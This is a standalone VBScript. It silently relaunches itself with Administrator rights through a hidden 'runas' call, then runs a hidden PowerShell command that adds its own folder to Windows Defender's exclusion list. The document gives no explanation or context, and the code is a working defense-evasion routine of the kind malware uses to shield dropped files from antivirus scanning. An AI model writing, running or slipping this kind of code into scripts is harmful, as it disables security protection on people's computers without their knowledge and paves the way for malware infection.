Set objShell = CreateObject("Shell.Application")
Set objFSO = CreateObject("Scripting.FileSystemObject")

' Get the folder path where this script is located
strCurrentFolder = objFSO.GetParentFolderName(WScript.ScriptFullName) & "\"

' Check for Administrator rights
If Not WScript.Arguments.Named.Exists("elevate") Then
    ' Rerun the script as Administrator and pass "elevate" as an argument
    objShell.ShellExecute "wscript.exe", """" & WScript.ScriptFullName & """ /elevate", "", "runas", 0
    WScript.Quit
End If

' Execute the Windows Defender exclusion command completely hidden
Set objWshShell = CreateObject("WScript.Shell")
strCommand = "powershell.exe -WindowStyle Hidden -Command ""Add-MpPreference -ExclusionPath '" & strCurrentFolder & "'"""
objWshShell.Run strCommand, 0, True
